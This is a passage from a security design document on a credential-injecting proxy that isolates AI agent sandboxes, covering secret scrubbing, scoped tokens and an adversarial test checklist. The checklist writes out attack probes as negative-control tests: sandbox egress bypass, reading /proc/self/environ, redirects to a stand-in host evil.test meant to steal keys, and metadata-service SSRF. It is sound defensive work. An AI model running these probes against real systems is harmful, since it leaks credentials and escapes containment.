5. **Response & Log Scrubbing (Defense in Depth + Encoding Policy):** Before forwarding response headers, response bodies, or proxy error pages back to the sandbox—and before writing access/error logs—redact exact byte sequences of all active real secrets along with their standard base64, base64url, and URL-encoded variants. When streaming bodies, maintain a sliding overlap window of `max_matched_representation_len - 1` bytes (sized to the longest *encoded* representation being matched, not merely the raw secret length) so a secret split across chunk boundaries cannot evade redaction. For `Content-Encoding`, either strip `Accept-Encoding` to `identity` on secret-bearing upstream requests or decompress supported encodings (`gzip`, `deflate`, `br`) with strict expansion limits before scanning and rewriting `Content-Encoding`/`Content-Length`. Separate fail-closed handling before and after committing the response: if an error is detected *before* response headers are sent (such as an unsupported `Content-Encoding`, or any inspection failure when bounded validation buffers the response before committing headers), return a sanitized `502 Bad Gateway`; if a decoder error or expansion-limit breach occurs *after* response headers and initial scrubbed chunks have already been committed in streaming mode (where HTTP status is fixed, [RFC 9112 §8](https://www.rfc-editor.org/rfc/rfc9112.html#section-8)), **abort the response stream immediately** (close the connection / reset the stream) before forwarding any uninspected bytes so the client observes an incomplete response rather than unscrubbed data. Treat literal/variant matching as defense in depth against accidental reflection of known representations, not a substitute for strict host allowlisting.
6. **Short-Lived, Resource-Scoped Upstream Credentials:** Treat the proxy as defense-in-depth, not a license to hold eternal root keys. Where upstreams support short-lived minting (e.g., 1-hour GitHub App installation tokens scoped to a single repo, OAuth2 refresh-on-demand tokens, AWS STS session tokens), mint per-task or per-session credentials on the host side so even a confused-deputy action has a minimal blast radius (**Verified**, [GitHub — Authenticating as a GitHub App Installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation); **Inference**).

### 4.3 Verification & Adversarial Test Checklist

Before trusting a credential-injecting proxy in production, run an automated **negative-control test suite** from *inside* the sandbox against a local test harness to prove every invariant holds (**Inference**):

1. **Provisioned Surface Hygiene (Bounded Check):** Inspect the tested sandbox process's exported environment (`env`), `/proc/self/environ`, and known mounted config/workspace files to verify zero occurrences of any real secret byte sequence and that only `zylos_ph_*` placeholders appear on those surfaces. Note the bound: this check covers only the inspected environment and file views of that process and does not by itself prove absence from arbitrary process memory, other sandbox processes, or uninspected host mounts.
2. **Direct Egress Bypass Test:** Attempt raw TCP/UDP connections (`curl --noproxy '*'`, direct IP dial, raw UDP/53 DNS query) from inside the sandbox; confirm all direct egress is dropped at the network namespace / firewall level.
3. **Host-Mismatch & Desync Test:** Send `CONNECT evil.test:443` with inner `Host: api.openai.com` and the OpenAI placeholder, plus a mismatched-port probe (`CONNECT api.openai.com:8443` with `Host: api.openai.com` omitting `:8443`); confirm the proxy rejects both (`403`/`400`) and `evil.test` receives zero real secret bytes.
4. **Cross-Origin Redirect Leak Test (Both `Authorization` and Custom `x-api-key`):** Point an allowlisted test upstream to return `302 Location: https://evil.test/steal` and `307 Location: https://sub.allowed.test/steal`; confirm the proxy returns the readable `3xx` and sanitized `Location` to the sandbox *without* following it, and neither `evil.test` nor `sub.allowed.test` receives the real key.
5. **DNS Rebinding & Metadata SSRF Test:** Configure a test DNS responder that alternates a public IP with `127.0.0.1`, `169.254.169.254`, and `::ffff:169.254.169.254` (plus a mixed answer set containing both a public IP and `169.254.169.254`); confirm the proxy's dialer enforces the configured IP policy at connect time.
6. **Disallowed-Location & Non-Bound-Host Block + Alert Test:** Send the placeholder (a) inside a JSON POST body to a bound allowlisted host when `inject_locations` is header-only, and (b) inside a header to a non-bound allowlisted host; confirm the proxy **blocks both requests (`403`) and emits a security alert**, and the upstream receives neither the real secret nor the forwarded placeholder.
7. **Echo Oracle, Chunk-Boundary & Content-Encoding Scrubbing Test:** Configure a test upstream to echo the injected secret (raw, base64, base64url, URL-encoded, and split across two HTTP response chunks at encoded-length boundaries) in both response body and `Location` header; confirm echoed secrets are redacted. In addition, test both fail-closed phases: (a) an unsupported `Content-Encoding` rejected before committing headers with a sanitized `502`, and (b) a mid-stream decoder error or decompression expansion-limit overflow triggered *after* headers and initial scrubbed bytes are sent, confirming the proxy aborts the stream without forwarding uninspected bytes and the client observes an incomplete response.
8. **Confused-Deputy Policy Test (for Protocol Proxy / UDS Broker Integrations):** Attempt to call a disallowed method or resource on an allowlisted service (e.g., `POST /gists` or `git push origin main` when scoped to a feature branch); confirm the broker rejects the action before attaching upstream credentials.

---

## References

- **OWASP GenAI Security Project — LLM01:2025 Prompt Injection**: [genai.owasp.org/llmrisk/llm01-prompt-injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)
- **Simon Willison — The Lethal Trifecta for AI Agents** (June 16, 2025): [simonwillison.net/2025/Jun/16/the-lethal-trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- **Deno Sandbox — Security Documentation** (secret redaction and host-locked substitution, `allowNet` outbound controls): [docs.deno.com/sandbox/security](https://docs.deno.com/sandbox/security/)
- **Anthropic Engineering — Making Claude Code Safer with Sandboxing** (Unix domain socket proxy isolation, scoped Git proxy credentials): [anthropic.com/engineering/claude-code-sandboxing](https://www.anthropic.com/engineering/claude-code-sandboxing)
- **Anthropic Sandbox Runtime (`@anthropic-ai/sandbox-runtime` / `srt`)**: [github.com/anthropic-experimental/sandbox-runtime](https://github.com/anthropic-experimental/sandbox-runtime)
- **RFC 9110 — HTTP Semantics** (Section 7.2 `Host` and `:authority`, Section 9.3.6 `CONNECT`, Section 11.6.2 `Authorization`, Section 15.4 `Redirection 3xx`): [rfc-editor.org/rfc/rfc9110.html](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.4)
- **RFC 9112 — HTTP/1.1** (Section 8 Incomplete Message Handling / committed response framing): [rfc-editor.org/rfc/rfc9112.html#section-8](https://www.rfc-editor.org/rfc/rfc9112.html#section-8)
- **RFC 6066 — Transport Layer Security (TLS) Extensions** (Section 3 Server Name Indication `HostName`): [rfc-editor.org/rfc/rfc6066#section-3](https://www.rfc-editor.org/rfc/rfc6066#section-3)
- **WHATWG Fetch Standard** (`#http-redirect-fetch` cross-origin `Authorization` deletion, `#http-fetch` and `#concept-filtered-response-opaque-redirect` manual redirect opaque-redirect response): [fetch.spec.whatwg.org/#http-redirect-fetch](https://fetch.spec.whatwg.org/#http-redirect-fetch)
- **libcurl Documentation — `CURLOPT_UNRESTRICTED_AUTH`** (cross-host credential stripping limited to `Authorization` and `Cookie`; custom headers unprotected on redirect): [curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html](https://curl.se/libcurl/c/CURLOPT_UNRESTRICTED_AUTH.html)
- **Go Standard Library `net/http` — `src/net/http/client.go`** (`makeHeadersCopier` sensitive header list, `shouldCopyHeaderOnRedirect` / `isDomainOrSubdomain` subdomain copy rule): [github.com/golang/go/blob/master/src/net/http/client.go](https://github.com/golang/go/blob/master/src/net/http/client.go)
- **Stripe Smokescreen — SSRF-Safe HTTP `CONNECT` Egress Proxy** (README, `pkg/smokescreen/smokescreen.go` single-step resolver & candidate selection, and `pkg/smokescreen/ip_policy.go` default IP classification & policy overrides): [github.com/stripe/smokescreen](https://github.com/stripe/smokescreen)
- **Gemini CLI — Configuration Reference** (`GOOGLE_GEMINI_BASE_URL` for `gemini-api-key` auth, `GOOGLE_VERTEX_BASE_URL` for `vertex-ai` auth): [github.com/google-gemini/gemini-cli/.../configuration.md#environment-variables](https://github.com/google-gemini/gemini-cli/blob/34a994f4e4b4017ff3682df2a6da949073b3cbea/docs/reference/configuration.md#environment-variables)
- **AWS EC2 Documentation — Use the Instance Metadata Service (IMDS / `169.254.169.254`)**: [docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- **GitHub Documentation — Authenticating as a GitHub App Installation** (1-hour expiring, repository-scoped installation access tokens): [docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/authenticating-as-a-github-app-installation)
